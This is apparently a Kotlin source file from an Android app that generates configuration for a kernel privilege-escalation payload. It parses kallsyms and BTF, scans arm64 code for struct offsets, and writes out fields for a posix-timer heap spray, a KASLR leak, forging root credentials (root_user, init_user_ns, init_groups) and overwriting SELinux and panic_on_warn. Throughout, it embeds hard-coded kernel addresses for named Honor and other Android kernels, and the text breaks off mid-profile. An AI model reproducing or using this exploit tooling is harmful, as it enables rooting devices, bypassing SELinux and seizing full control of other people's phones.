package com.extractkit.app

import java.text.SimpleDateFormat
import java.util.Date
import java.util.Locale

/** kallsyms 文本解析：`kallsyms_dump.py` 输出或 System.map 都能吃。 */
object Kallsyms {

    fun parse(text: String): Map<String, Long> {
        val out = HashMap<String, Long>()
        for (raw in text.lineSequence()) {
            val line = raw.trim()
            if (line.isEmpty() || line.startsWith("#")) continue
            val parts = line.split(Regex("\\s+"))
            if (parts.size < 2) continue
            // 内核地址形如 ffffffc0803afc58，16 位十六进制会溢出 Long，
            // 必须先按 ULong 解析再转回（toLongOrNull 会直接返回 null）
            val addr = parts[0].toULongOrNull(16)?.toLong() ?: continue
            val name = if (parts.size >= 3 && parts[1].length == 1) parts[2] else parts[1]
            out.putIfAbsent(name, addr)
        }
        return out
    }
}

/** 从 BTF 取出来的结构体布局。 */
data class Offsets(
    val itimerSize: Int,
    val itimerNode: Int,
    val itimerHead: Int,
    val itimerElist: Int,
    val itimerFiring: Int,
    val itimerHandling: Int,
    val taskCred: Int,
    val taskComm: Int,
    val credSize: Int,
    val credUid: Int,
    val credSecurity: Int,
    val credUser: Int,
    val credUserNs: Int,
    val credUcounts: Int,
    val credGroups: Int,
) {
    fun pretty(): String = buildString {
        appendLine("k_itimer      size=${hex(itimerSize)}  node=${hex(itimerNode)}  head=${hex(itimerHead)}")
        appendLine("k_itimer      elist=${hex(itimerElist)} firing=${hex(itimerFiring)} handling=${hex(itimerHandling)}")
        appendLine("task_struct   cred=${hex(taskCred)}  comm=${hex(taskComm)}")
        appendLine("cred          size=${hex(credSize)} uid=${hex(credUid)}")
        appendLine("cred          security=${hex(credSecurity)} user=${hex(credUser)}")
        appendLine("cred          user_ns=${hex(credUserNs)} ucounts=${hex(credUcounts)} groups=${hex(credGroups)}")
    }

    private fun hex(v: Int) = "0x" + Integer.toHexString(v)
}

object ConfigGen {

    /** 需要从 kallsyms 里拿到的符号。 */
    val REQUIRED_SYMBOLS = listOf(
        "do_timer_create",
        "selinux_state",
        "panic_on_warn",
        "root_user",
        "init_user_ns",
        "init_ucounts",
        "init_groups",
    )

    /**
     * 真正决定「能不能拼出一份能跑的 cfg」的符号。
     *
     * `panic_on_warn` 是**条件必需**：payload 只在运行时读到
     * `/proc/sys/kernel/panic_on_warn != 0` 时才会去抹它（那种内核上不自尽是会被
     * panic 打断的）。绝大多数 Android 内核是 0，所以缺它照样能跑；缺的时候 cfg 里写
     * 0 当「未知」，payload 端见到 0 会：sysctl==0 直接跳过，sysctl!=0 直接
     * CHAIN_STOP:panic_on_warn_set（明确拒绝，不赌内核崩）。
     */
    val CORE_SYMBOLS = REQUIRED_SYMBOLS - "panic_on_warn"

    /**
     * 拼 fake cred 必须的 4 个锚点（内核静态地址，第三方二进制里也是直接内嵌这四个）。
     * 它们与内核 text 无关：只要这 4 个在，就能把 cred 的 user/user_ns/ucounts/groups
     * 指到内核自带的 init_* 结构上，不需要 do_timer_create / selinux_state。
     */
    /**
     * 拼 fake cred 真正绕不开的锚点。
     *
     * `init_ucounts` 不在里面：它是 5.14 才引入的字段，5.10 的 `struct cred` 里
     * 根本没有 `ucounts`（5.10 的 `credUcounts` 就是 `credGroups` 同一个值），
     * 硬写进去等于把所有者的 `group_info` 覆盖成内核指针，必崩。payload 侧见到
     * `INIT_UCOUNTS_STATIC == 0` 会跳过这一项。
     */
    val ANCHOR_SYMBOLS = listOf("root_user", "init_user_ns", "init_groups")

    /** 只有设备上能测出来的部分（tracepoint id 与三处 call site）。 */
    data class Measured(
        val evCacheAlloc: Int = 269,
        val evCacheFree: Int = 272,
        val evPageFree: Int = 273,
        val evPageAlloc: Int = 275,
        val evPcpuDrain: Int = 277,
        val timerSiteOffset: Int = 0x94,
        val credSiteLow21: Int = 0x38458,
        val credReq: Int = 0xB8,
        val credAlloc: Int = 0xC0,
        val taskAllocLow21: Int = 0x1CB240,
        val taskAllocBytes: Int = 0x12C0,
        val objectsPerSlab: Int = 31,
        val paddingSlabs: Int = 150,
        val ntimers: Int = 4096,
        val victimIdx: Int = 2048,
        val lockers: Int = 3,
        val vmaCount: Long = 50000,
        val selinuxBlobOff: Int = 0x8,
        val selinuxSidKernel: Int = 1,
        // EXKEXT01: kernel-layout fields that 6.6 reads from cfg and 6.12 now reads too.
        // These are explicit, overridable measurements; C has no fallback constants for them.
        val credBlobOff: Int = 0x1f00,
        val credCapInheritableOff: Int = 0x30,
        val credCapEffectiveOff: Int = 0x40,
        val credCapStride: Int = 8,
        val timerRbRightRel: Int = 8,
        val timerRbLeftRel: Int = 16,
        val selinuxOsidOff: Int = 0,
        val selinuxSidOff: Int = 4,
        val selinuxEnforcingBias: Int = -7,
        val traceKmemSiteOff: Int = 8,
        val traceKmemPtrOff: Int = 16,
        val traceKmemReqOff: Int = 24,
        val traceKmemAllocOff: Int = 32,
        val traceKmemRecordMin: Int = 28,
        val tracePagePfnOff: Int = 8,
        val tracePageOrderOff: Int = 16,
        // 6.6 emits "page@0 pfn@8 ... gfp@32" (existing parser reads p+32); 6.12 uses gfp@24.
        // 6.12 profiles override this to 24; the base default preserves the 6.6 wire layout.
        val tracePageGfpOff: Int = 32,
        val tracePageMigratetypeOff: Int = 32,
        val timerObjectsPerSlab: Int = 32,
    )

    fun offsetsFromBtf(btf: Btf): Offsets {
        fun need(struct: String, member: String): Int =
            btf.memberOffset(struct, member)
                ?: throw IllegalStateException("BTF 里 $struct.$member 找不到")
        return Offsets(
            itimerSize = btf.sizeOf("k_itimer") ?: throw IllegalStateException("BTF 里没有 k_itimer"),
            itimerNode = need("k_itimer", "node"),
            itimerHead = need("k_itimer", "head"),
            itimerElist = need("k_itimer", "elist"),
            itimerFiring = need("k_itimer", "firing"),
            itimerHandling = need("k_itimer", "handling"),
            taskCred = need("task_struct", "cred"),
            taskComm = need("task_struct", "comm"),
            credSize = btf.sizeOf("cred") ?: throw IllegalStateException("BTF 里没有 cred"),
            credUid = need("cred", "uid"),
            credSecurity = need("cred", "security"),
            credUser = need("cred", "user"),
            credUserNs = need("cred", "user_ns"),
            credUcounts = need("cred", "ucounts"),
            credGroups = need("cred", "group_info"),
        )
    }

    /**
     * cred slab 的对象字节数（CRED_ALLOC）。
     *
     * `cred_init()` 用 `kmem_cache_create("cred_jar", sizeof(struct cred), 0,
     * `SLAB_HWCACHE_ALIGN|…)`；SLAB_HWCACHE_ALIGN 会把对象大小向上取整到
     * cache line（arm64 上是 64 B）。9.457 之前这里按 16 对齐算，credSize
     * 落在 (192, 208] 之类区间时会算小一档，与真实 slab 对不上。
     */
    fun credSlabObjectBytes(credSize: Int): Int = (credSize + 63) / 64 * 64

    /**
     * 没有 BTF 的镜像（典型是 5.10 那一代）用指令挖偏移。
     *
     * BTF 只是「结构布局的说明书」，而内核里三处 `kmem_cache_create` 调用都把
     * `sizeof(struct ...)` 当成参数传进去，`exit_creds()` 又会把 `tsk->cred`
     * 清成 NULL —— 这四处都是定长编码，读得出来：
     *
     *  - `init_posix_timers`  → `kmem_cache_create("posix_timers", sizeof(struct k_itimer), …)`
     *  - `fork_init`          → `kmem_cache_create_usercopy("task_struct", sizeof(struct task_struct), …)`
     *  - `cred_init`          → `kmem_cache_create("cred_jar", sizeof(struct cred), …)`
     *  - `exit_creds`         → `tsk->cred = NULL`（`STR XZR, [X0, #imm]`）
     *
     * cred 内部的字段位置由 `sizeof(struct cred)` 反推（各代都成立）：
     * `group_info` 在末尾 `rcu_head` 之前（size−0x18），往前依次
     * user_ns / user / security，KMI≥5.14 还要多一个 ucounts。
     */
    fun offsetsFromCode(image: ByteArray, syms: Map<String, Long>, base: Long): Offsets? {
        fun fileOff(name: String): Int? {
            val a = syms[name] ?: return null
            val off = a - base
            return if (off in 0 until image.size - 256) off.toInt() else null
        }

        fun word(p: Int): Long {
            if (p < 0 || p + 4 > image.size) return 0
            return ((image[p].toLong() and 0xFF) or
                ((image[p + 1].toLong() and 0xFF) shl 8) or
                ((image[p + 2].toLong() and 0xFF) shl 16) or
                ((image[p + 3].toLong() and 0xFF) shl 24))
        }

        /**
         * 在函数体里找「MOVZ W1/W2,#imm 紧跟着 BL」——`kmem_cache_create(name, size, align, flags, ctor)`
         * 的第 2 个参数就是 sizeof，编译器通常落在 w1（少数版本用 w2）。
         * 只扫 0x600 字节，找不到就放弃（不会瞎猜）。
         */
        fun sizeArg(fn: String, lo: Int, hi: Int): Int? {
            val start = fileOff(fn) ?: return null
            var lastW1 = -1
            var lastW2 = -1
            var p = start
            val end = minOf(start + 0x600, image.size - 4)
            while (p < end) {
                val w = word(p)
                val top = w and 0xFF800000L
                val rd = (w and 0x1FL).toInt()
                if ((top == 0x52800000L || top == 0xD2800000L) && (rd == 1 || rd == 2)) {
                    val imm = (w ushr 5) and 0xFFFF
                    val hw = ((w ushr 21) and 0x3L).toInt()
                    val v = (imm shl (16 * hw)).toInt()
                    if (rd == 1) lastW1 = v else lastW2 = v
                } else if ((w and 0xFC000000L) == 0x94000000L) {   // BL
                    val cand = if (lastW1 >= 0) lastW1 else lastW2
                    if (cand in lo..hi && cand % 8 == 0) return cand
                    lastW1 = -1
                    lastW2 = -1
                }
                p += 4
            }
            return null
        }

        /**
         * `STR XZR, [Xn, #imm]`：exit_creds 先清 `real_cred`、再清 `cred`。
         * 结构体里 `cred` 紧跟 `real_cred`，所以取**第二个** store；只找到一个时 +8。
         */
        fun taskCredOff(): Int? {
            val start = fileOff("exit_creds") ?: return null
            var p = start
            val end = minOf(start + 0x200, image.size - 4)
            val hits = ArrayList<Int>(4)
            while (p < end) {
                val w = word(p)
                if ((w and 0xFFC00000L) == 0xF9000000L && (w and 0x1FL) == 31L) {
                    val off = (((w ushr 10) and 0xFFFL).toInt() * 8)
                    if (off in 0x400..0x1600 && !hits.contains(off)) hits.add(off)
                    if (hits.size >= 2) break
                }
                p += 4
            }
            return when {
                hits.size >= 2 -> maxOf(hits[0], hits[1])
                hits.size == 1 -> hits[0] + 8
                else -> null
            }
        }

        // `init_posix_timers` 在部分 5.10 内核里连符号都没有（140,445 个符号里就缺它），
        // 这时把尺寸留 0：payload 见到 0 就只按 call site 认对象，不按尺寸过滤。
        val itimerSize = sizeArg("init_posix_timers", 0x80, 0x400) ?: 0
        val credSize = sizeArg("cred_init", 0x80, 0x200) ?: return null
        val taskSize = sizeArg("fork_init", 0x600, 0x3000) ?: return null
        val taskCred = taskCredOff() ?: return null

        val big = credSize >= 0xB0
        val security = credSize - if (big) 0x38 else 0x30
        val user = security + 8
        val userNs = user + 8
        val groups = credSize - 0x18
        // KMI < 5.14 没有 ucounts：与 groups 同值 → payload 会自动跳过写入
        val ucounts = if (big) userNs + 8 else groups

        return Offsets(
            itimerSize = itimerSize,
            itimerNode = 0x78,
            itimerHead = 0,
            itimerElist = 0,
            itimerFiring = 0,
            itimerHandling = 0,
            taskCred = taskCred,
            taskComm = taskCred + 0x10,
            credSize = credSize,
            credUid = if (big) 8 else 4,
            credSecurity = security,
            credUser = user,
            credUserNs = userNs,
            credUcounts = ucounts,
            credGroups = groups,
        )
    }

    /**
     * 生成 payload 运行时读的 device.cfg（336 字节）。
     * 字段顺序必须和 payload/src/runtime_cfg.h 的 load_device_cfg() 一一对应，
     * 否则 payload 会静默回落到编译期默认值。
     */
    /** payload 的 g_ka_names 顺序；cfg v3 按这个顺序写锚点，sched 泄漏靠它。 */
    val SCHED_ANCHOR_NAMES = listOf(
        "pick_next_task_fair", "__schedule", "finish_task_switch", "try_to_wake_up",
        "worker_thread", "rcu_gp_kthread", "wake_up_new_task",
    )

    /** 从完整符号表里取 sched 锚点（按 SCHED_ANCHOR_NAMES 顺序，缺的写 0）。 */
    fun schedAnchorsFor(syms: Map<String, Long>): List<Long> =
        SCHED_ANCHOR_NAMES.map { syms[it] ?: 0L }

    /** 直接把一条内置 profile 拼成 cfg（测试与「导出 profile」用）。 */
    fun cfgBytesFor(p: Profile): ByteArray? =
        runCatching { emitCfgBlob(p.symbols, p.offsets, p.measured, p.schedAnchors) }.getOrNull()

    fun emitCfgBlob(syms: Map<String, Long>, off: Offsets, m: Measured, schedAnchors: List<Long> = emptyList()): ByteArray {
        // 双模：锚点是硬需求（拼 fake cred 要用），内核 text 符号是可选需求。
        // 缺 do_timer_create / selinux_state 时 cfg 里这两项写 0，payload 会自动
        // 切到 offsets-only（只靠结构偏移 + 尺寸类 + 堆喷），不再需要 KASLR slide。
        require(ConfigGen.ANCHOR_SYMBOLS.all { (syms[it] ?: 0L) != 0L }) { "kallsyms 缺 cred 锚点符号" }
        val timerSym = syms["do_timer_create"] ?: 0L
        val staticTimer = if (timerSym != 0L) timerSym + m.timerSiteOffset.toLong() else 0L
        val u64 = listOf(
            staticTimer,
            staticTimer and 0x1FFFFF,
            syms["selinux_state"] ?: 0L,
            syms["panic_on_warn"] ?: 0L,
            syms["root_user"] ?: 0L,
            syms["init_user_ns"] ?: 0L,
            // 5.10 没有 ucounts（5.14 才引入）→ 写 0，payload 会跳过这一项
            syms["init_ucounts"] ?: 0L,
            syms["init_groups"] ?: 0L,
            off.taskCred.toLong(),
            off.taskComm.toLong(),
            m.taskAllocLow21.toLong(),
            m.taskAllocBytes.toLong(),
            m.taskAllocBytes.toLong(),
            m.credReq.toLong(),
            m.credAlloc.toLong(),
            m.credSiteLow21.toLong(),
            off.itimerSize.toLong(),
            off.itimerNode.toLong(),
            off.itimerHead.toLong(),
            off.itimerElist.toLong(),
            off.itimerFiring.toLong(),
            off.itimerHandling.toLong(),
            off.itimerSize.toLong(),
            off.credUid.toLong(),
            off.credSecurity.toLong(),
            off.credUser.toLong(),
            off.credUserNs.toLong(),
            off.credUcounts.toLong(),
            off.credGroups.toLong(),
            m.credBlobOff.toLong(),
            m.selinuxBlobOff.toLong(),
            m.selinuxSidKernel.toLong(),
            0x1ffffffffffL,
            m.ntimers.toLong(),
            m.victimIdx.toLong(),
            (m.paddingSlabs * m.objectsPerSlab).toLong(),
            m.lockers.toLong(),
            m.vmaCount,
        )
        require(u64.size == 38) { "字段数应为 38，实际 ${u64.size}" }
        val ev = intArrayOf(
            m.evCacheAlloc, m.evCacheFree, m.evPageFree, m.evPageAlloc, m.evPcpuDrain,
        )
        val out = java.io.ByteArrayOutputStream()
        out.write("EXKCFG01".toByteArray(Charsets.US_ASCII))
        out.write(byteArrayOf(38, 0, 0, 0))                     // 小端 u32：38 字段
        val buf = java.nio.ByteBuffer.allocate(8).order(java.nio.ByteOrder.LITTLE_ENDIAN)
        u64.forEach { v ->
            buf.clear(); buf.putLong(v); out.write(buf.array())
        }
        ev.forEach { v ->
            buf.clear(); buf.putInt(v); out.write(buf.array(), 0, 4)
        }
        // v3 可选段：u32 个数 + 每个 u64 锚点（顺序 = payload 的 g_ka_names）
        // 保留 0 占位：payload 的 ka_prepare() 按位置把 g_cfg.anchors[i] 映射到 g_ka_names[i]，
        // 过滤 0 会把后面的锚点前移成错误符号。
        val an = schedAnchors.take(8)
        buf.clear(); buf.putInt(an.size); out.write(buf.array(), 0, 4)
        an.forEach { v ->
            buf.clear(); buf.putLong(v); out.write(buf.array())
        }
        // EXKEXT01 is appended after the variable-length anchor section. Old payloads
        // ignore trailing bytes; the new runtime requires this exact extension.
        val ext = longArrayOf(
            m.credCapInheritableOff.toLong(), m.credCapEffectiveOff.toLong(), m.credCapStride.toLong(),
            m.timerRbRightRel.toLong(), m.timerRbLeftRel.toLong(),
            m.selinuxOsidOff.toLong(), m.selinuxSidOff.toLong(), m.selinuxEnforcingBias.toLong(),
            m.traceKmemSiteOff.toLong(), m.traceKmemPtrOff.toLong(), m.traceKmemReqOff.toLong(),
            m.traceKmemAllocOff.toLong(), m.tracePagePfnOff.toLong(), m.tracePageOrderOff.toLong(),
            m.tracePageGfpOff.toLong(), m.tracePageMigratetypeOff.toLong(),
            m.timerObjectsPerSlab.toLong(), m.traceKmemRecordMin.toLong(),
        )
        require(ext.size == 18) { "EXKEXT01 字段数应为 18，实际 ${ext.size}" }
        require(m.credCapStride == 8) { "cred capability 组宽度必须为 8" }
        require(m.credCapInheritableOff + 5 * m.credCapStride <= off.credSecurity) { "cred caps 越界" }
        require(m.timerRbRightRel.toLong() < off.itimerSize && m.timerRbLeftRel.toLong() < off.itimerSize) { "rb 子偏移越界" }
        require(m.timerObjectsPerSlab > 0) { "timerObjectsPerSlab 必须为正" }
        out.write("EXKEXT01".toByteArray(Charsets.US_ASCII))
        buf.clear(); buf.putInt(ext.size); out.write(buf.array(), 0, 4)
        buf.clear(); buf.putInt(0); out.write(buf.array(), 0, 4)
        ext.forEach { v ->
            buf.clear(); buf.putLong(v); out.write(buf.array())
        }
        // 这里不抛错：CalibrationModel.kt:649 直接调用本函数写盘/下发且未包 runCatching。
        // 合法性由标定链路入口 cfgBytesForCurrentKernel() 的 takeIf { cfgBlobValid } 把关。
        return out.toByteArray()
    }

    /**
     * 内置 profile：把这台机器（PPG-AN00 / 6.6.118-android15-8-g554929766a0d）
     * 标定出来的全套常量编译进 App。同内核设备开箱即用，不用再选 boot.img。
     */
    data class Profile(
        val name: String,
        val prefix: String,
        val release: String,
        val symbols: Map<String, Long>,
        val offsets: Offsets,
        val measured: Measured,
        /** EK-CALIB 内核表要用的绝对地址；0 表示该 profile 没记（旧文件） */
        val timerLink: Long = 0,
        val credLink: Long = 0,
        /**
         * 同一份内核 release 可能在多个机型上共用（例如 MTN-AN00 / MTN-AN80 同为
         * 6.1.157-android14-11-g19a495a97bff，boot.img 与内核逐字节相同，call site 也一样）。
         * 但 release 相同也可能真的不是同一份内核（AMG-AN00 / AMP-AN10 就不同），
         * 所以按 Build.MODEL 精确匹配；空 = 不限机型。
         */
        val models: List<String> = emptyList(),
        /** sched 泄漏用的文本锚点（按 payload g_ka_names 顺序：pick_next_task_fair、__schedule、finish_task_switch、try_to_wake_up、worker_thread、rcu_gp_kthread、wake_up_new_task） */
        val schedAnchors: List<Long> = emptyList(),
        /**
         * 9.296：这条 profile 的出处（哪一份 boot.img / Image dump 标定出来的）。
         *
         * 只做溯源，不参与 cfg 计算、不影响匹配：常量本身仍然全部编译进 symbols /
         * offsets / measured。留空 = 早期条目没记出处。
         */
        val bootSha256: String = "",
        /** 9.296：一句话说明（机型、dump 形态、校验过什么）。同样只做溯源。 */
        val provenance: String = "",
    )

    /**
     * 内置档原始表（不含 ServerProfiles.list）。改成 internal 是为了让跨字段不变量测试
     * （ConfigInvariantsTest，审查 G3-03）能只卡内置数据 —— PROFILES 里混了服务端档，
     * 那些档的符号表可能不全，会让结构不变量误红。
     */
    internal val BUILTIN_PROFILES: List<Profile> = listOf(
        Profile(
            name = "HONOR PPG-AN00 / 6.6.118-android15-8",
            prefix = "6.6.118-android15-8-g554929766a0d",
            models = listOf("PPG-AN00"),
            release = "6.6.118-android15-8-g554929766a0d-abogki544555896-4k",
            symbols = mapOf(
                "do_timer_create" to 0xFFFFFFC0803AFC58uL.toLong(),
                "selinux_state" to 0xFFFFFFC0823BA418uL.toLong(),
                "panic_on_warn" to 0xFFFFFFC08216AE0CuL.toLong(),
                "root_user" to 0xFFFFFFC08218F228uL.toLong(),
                "init_user_ns" to 0xFFFFFFC08218EF98uL.toLong(),
                "init_ucounts" to 0xFFFFFFC082190CF8uL.toLong(),
                "init_groups" to 0xFFFFFFC082190788uL.toLong(),
            ),
            offsets = Baseline.offsets,
            measured = Measured(),
        ),
        // ---- 由工具链从固件 Image 反解生成（tools: ProfileGenTest）----

        // ---- 9.491：用户 m14704 的镜像样本里，表里原本没有的两条（静态反解，未真机）----
        // 由 BatchProfileGenTest 从 kallsyms + BTF + call site bl 自动生成；provenance 记出处。
        // 这批 10 个样本里其余 8 条（含 vivo 6.12.58-gdf8d34cadbf7、6.6.118-ga812a1946391、
        // MTN-AN80 6.1.157-g19a495a97bff、6.1.128-g52c266270871…）表里早已收录，未重复添加。
        // 未收录：5.15.194/197（ksyms 不完整，已从内置表移除）、6.6.118-g0908354dac1b
        // （timer=0xA8 / cred=0xE4064 与同 KMI 兄弟差一个量级，疑似认错 bl，等复核）。
        Profile(
            name = "6.12.69-android16-6 (boot_a)",
            prefix = "6.12.69-android16-6-g5fd39602326e",
            release = "6.12.69-android16-6-g5fd39602326e-ab16372235-4k",
            symbols = mapOf(
                "do_timer_create" to 0xFFFFFFC0803577A8uL.toLong(),
                "selinux_state" to 0xFFFFFFC082888890uL.toLong(),
                "panic_on_warn" to 0xFFFFFFC0825DADE0uL.toLong(),
                "root_user" to 0xFFFFFFC082602170uL.toLong(),
                "init_user_ns" to 0xFFFFFFC082601EF8uL.toLong(),
                "init_ucounts" to 0xFFFFFFC082603B08uL.toLong(),
                "init_groups" to 0xFFFFFFC082603638uL.toLong(),
            ),
            offsets = Offsets(
                itimerSize = 0x100, itimerNode = 0x78, itimerHead = 0x98, itimerElist = 0xA8,
                itimerFiring = 0xB8, itimerHandling = 0xC0,
                taskCred = 0x900, taskComm = 0x910,
                credSize = 0xB8, credUid = 0x8,
                credSecurity = 0x80, credUser = 0x88,
                credUserNs = 0x90, credUcounts = 0x98, credGroups = 0xA0,
            ),
            measured = Measured(
                timerSiteOffset = 0x94,
                credSiteLow21 = 0x1099F4,
                taskAllocLow21 = 0xF4320,
                taskAllocBytes = 0x1440,
                credReq = 0xB8,
                credAlloc = 0xC0,
                tracePageGfpOff = 24,
            ),
            bootSha256 = "0e349c17f46bc9cacfb3afa4b9c7dba70b8cb5a19018c9ac4970ddbcf364b2bc",
            provenance = "boot_a.img（6.12.69-g5fd39602326e）反解，BTF+kallsyms+bl，静态值未真机",
        ),
        Profile(
            name = "boot (4) 6.1.157-android14-11-g8ad5c88ab453",
            prefix = "6.1.157-android14-11-g8ad5c88ab453",
            release = "6.1.157-android14-11-g8ad5c88ab453",
            symbols = mapOf(
                "do_timer_create" to 0xFFFFFFC0083C0EECuL.toLong(),
                "selinux_state" to 0xFFFFFFC00A6FDE40uL.toLong(),
                "panic_on_warn" to 0xFFFFFFC00A0AAE0CuL.toLong(),
                "root_user" to 0xFFFFFFC00A0D09D8uL.toLong(),
                "init_user_ns" to 0xFFFFFFC00A0D0748uL.toLong(),
                "init_ucounts" to 0xFFFFFFC00A0D2268uL.toLong(),
                "init_groups" to 0xFFFFFFC00A0D1CF8uL.toLong(),
            ),
            offsets = Offsets(
                itimerSize = 0x108, itimerNode = 0x78, itimerHead = 0x98, itimerElist = 0xA8,
                itimerFiring = 0xB8, itimerHandling = 0xC0,
                taskCred = 0x838, taskComm = 0x848,
                credSize = 0xB0, credUid = 0x4,
                credSecurity = 0x78, credUser = 0x80,
                credUserNs = 0x88, credUcounts = 0x90, credGroups = 0x98,
            ),
            measured = Measured(
                timerSiteOffset = 0x94,
                credSiteLow21 = 0x8DE68,
                taskAllocLow21 = 0x1971D4,
                taskAllocBytes = 0x12C0,
                credReq = 0xB0,
                credAlloc = 0xC0,
            ),
            bootSha256 = "409336df2cf3405175ab88c03bcada74738d7734ad1e7f887ac60a3386f451ca",
            provenance = "boot (4).img（6.1.157-g8ad5c88ab453）反解，BTF+kallsyms+bl，静态值未真机",
        ),
        Profile(
            name = "PPG-AN00 / 6.6.89-android15-8 (FW135)",
            prefix = "6.6.89-android15-8-g082e5a98dac1",
            release = "6.6.89-android15-8-g082e5a98dac1-abogki463734347-4k",
            symbols = mapOf(
                "do_timer_create" to 0xFFFFFFC0803985E4uL.toLong(),
                "selinux_state" to 0xFFFFFFC082396FD8uL.toLong(),
                "panic_on_warn" to 0xFFFFFFC08214AE08uL.toLong(),
                "root_user" to 0xFFFFFFC08216F130uL.toLong(),
                "init_user_ns" to 0xFFFFFFC08216EEA0uL.toLong(),
                "init_ucounts" to 0xFFFFFFC082170C00uL.toLong(),
                "init_groups" to 0xFFFFFFC082170690uL.toLong(),
                // 下面几项由 tools/gen-honor-syms.py 从本机解包的 Image 里取（FW135）
                "init_task" to 0xFFFFFFC08215E280uL.toLong(),
                "init_cred" to 0xFFFFFFC082170698uL.toLong(),
                "modules_disabled" to 0xFFFFFFC082378560uL.toLong(),
                "kptr_restrict" to 0xFFFFFFC08215BD20uL.toLong(),
                "init_net" to 0xFFFFFFC0823D2EC0uL.toLong(),
                "kallsyms_lookup_name" to 0xFFFFFFC0807A8738uL.toLong(),
            ),
            offsets = Offsets(
                itimerSize = 0x108, itimerNode = 0x78, itimerHead = 0x98, itimerElist = 0xA8,
                itimerFiring = 0xB8, itimerHandling = 0xC0,
                taskCred = 0x820, taskComm = 0x830,
                credSize = 0xB8, credUid = 0x8,
                credSecurity = 0x80, credUser = 0x88,
                credUserNs = 0x90, credUcounts = 0x98, credGroups = 0xA0,
            ),
            models = listOf("PPG-AN00"),
            measured = Measured(
                timerSiteOffset = 0x94,
                credSiteLow21 = 0x64F08,
                taskAllocLow21 = 0x607FC,
                taskAllocBytes = 0x12C0,
                credReq = 0xB8,
                credAlloc = 0xC0,
            ),
        ),

        // 与 stock_boot_b.img（AMG-AN00，kernel 段 sha256 84de5b00…）逐字节比对：整段 39,574,016 B
        // 只有 40 B 不同，且全落在两处 .note.gnu.build-id（文件偏移 17535528 / 23711724），
        // 代码段、rodata、kallsyms 表全部相同 ⇒ 本条的 symbols / offsets / measured 对两个机型通用，
        // 不再复制第二条 profile（profileFor 只按 kernelKey 认，机型不参与判定）。
        Profile(
            name = "AMG-AN00/AMP-AN10 / 6.1.157-android14-11",
            prefix = "6.1.157-android14-11-g2646292297b1",
            models = listOf("AMG-AN00", "AMP-AN10"),
            release = "6.1.157-android14-11-g2646292297b1",
            symbols = mapOf(
                "do_timer_create" to 0xFFFFFFC0083BEC84uL.toLong(),
                "selinux_state" to 0xFFFFFFC00A6FCA00uL.toLong(),
                "panic_on_warn" to 0xFFFFFFC00A0AAE08uL.toLong(),
                "root_user" to 0xFFFFFFC00A0D09D8uL.toLong(),
                "init_user_ns" to 0xFFFFFFC00A0D0748uL.toLong(),
                "init_ucounts" to 0xFFFFFFC00A0D2268uL.toLong(),
                "init_groups" to 0xFFFFFFC00A0D1CF8uL.toLong(),
            ),
            offsets = Offsets(
                itimerSize = 0x108, itimerNode = 0x78, itimerHead = 0x98, itimerElist = 0xA8,
                itimerFiring = 0xB8, itimerHandling = 0xC0,
                taskCred = 0x838, taskComm = 0x848,
                credSize = 0xB0, credUid = 0x4,
                credSecurity = 0x78, credUser = 0x80,
                credUserNs = 0x88, credUcounts = 0x90, credGroups = 0x98,
            ),
            measured = Measured(
                timerSiteOffset = 0x94,
                credSiteLow21 = 0xE6C6C,
                taskAllocLow21 = 0x19F600,
                taskAllocBytes = 0x12C0,
                credReq = 0xB0,
                credAlloc = 0xB0,
            ),
            // 两份 boot.img 的内核代码相同、build-id 不同，bootSha256 只做溯源，这里记 AMG 那份；
            // AMP（荣耀300 PRO 10.0.0.175）的 kernel 段 sha256 是 7cee5cf2d9b4…，KNOWN 表里已按机型分开记。
            provenance = "AMG-AN00 stock_boot_b.img（kernel 84de5b00…）+ AMP-AN10 荣耀300PRO 10.0.0.175" +
                "（kernel 7cee5cf2…，仅两处 build-id note 不同）；BTF+kallsyms 静态值，未真机",
        ),
        // MTN-AN00 与 MTN-AN80 用的是同一份 boot.img（sha256 136b7db0…），
        // 内核也逐字节相同（Image d12938d9…，仅切法差 56 字节前缀），
        // 因此 call site 必须一致；外部档案与本地重解都是 0x94 / 0x10B7F8 / 0x19ECC0。

        Profile(
            name = "MTN-AN00/AN80 / 6.1.157-android14-11",
            prefix = "6.1.157-android14-11-g19a495a97bff",
            release = "6.1.157-android14-11-g19a495a97bff",
            models = listOf("MTN-AN00", "MTN-AN80"),
            symbols = mapOf(
                "do_timer_create" to 0xFFFFFFC0083BE82CuL.toLong(),
                "selinux_state" to 0xFFFFFFC00A6FCA40uL.toLong(),
                "panic_on_warn" to 0xFFFFFFC00A0AAE08uL.toLong(),
                "root_user" to 0xFFFFFFC00A0D09D8uL.toLong(),
                "init_user_ns" to 0xFFFFFFC00A0D0748uL.toLong(),
                "init_ucounts" to 0xFFFFFFC00A0D2268uL.toLong(),
                "init_groups" to 0xFFFFFFC00A0D1CF8uL.toLong(),
            ),
            offsets = Offsets(
                itimerSize = 0x108, itimerNode = 0x78, itimerHead = 0x98, itimerElist = 0xA8,
                itimerFiring = 0xB8, itimerHandling = 0xC0,
                taskCred = 0x838, taskComm = 0x848,
                credSize = 0xB0, credUid = 0x4,
                credSecurity = 0x78, credUser = 0x80,
                credUserNs = 0x88, credUcounts = 0x90, credGroups = 0x98,
            ),
            measured = Measured(
                timerSiteOffset = 0x94,
                credSiteLow21 = 0x10B7F8,
                taskAllocLow21 = 0x19ECC0,
                taskAllocBytes = 0x12C0,
                credReq = 0xB0,
                credAlloc = 0xB0,
            ),
        ),

        Profile(
            name = "PPG-AN00 / 6.6.89-android15-8",
            prefix = "6.6.89-android15-8-g660f666ec112",
            models = listOf("PPG-AN00"),
            release = "6.6.89-android15-8-g660f666ec112-abogki430809029-4k",
            symbols = mapOf(
                "do_timer_create" to 0xFFFFFFC0803986ACuL.toLong(),
                "selinux_state" to 0xFFFFFFC082396FD8uL.toLong(),
                "panic_on_warn" to 0xFFFFFFC08214AE08uL.toLong(),
                "root_user" to 0xFFFFFFC08216F130uL.toLong(),
                "init_user_ns" to 0xFFFFFFC08216EEA0uL.toLong(),
                "init_ucounts" to 0xFFFFFFC082170C00uL.toLong(),
                "init_groups" to 0xFFFFFFC082170690uL.toLong(),
            ),
            offsets = Offsets(
                itimerSize = 0x108, itimerNode = 0x78, itimerHead = 0x98, itimerElist = 0xA8,
                itimerFiring = 0xB8, itimerHandling = 0xC0,
                taskCred = 0x820, taskComm = 0x830,
                credSize = 0xB8, credUid = 0x8,
                credSecurity = 0x80, credUser = 0x88,
                credUserNs = 0x90, credUcounts = 0x98, credGroups = 0xA0,
            ),
            measured = Measured(
                timerSiteOffset = 0x94,
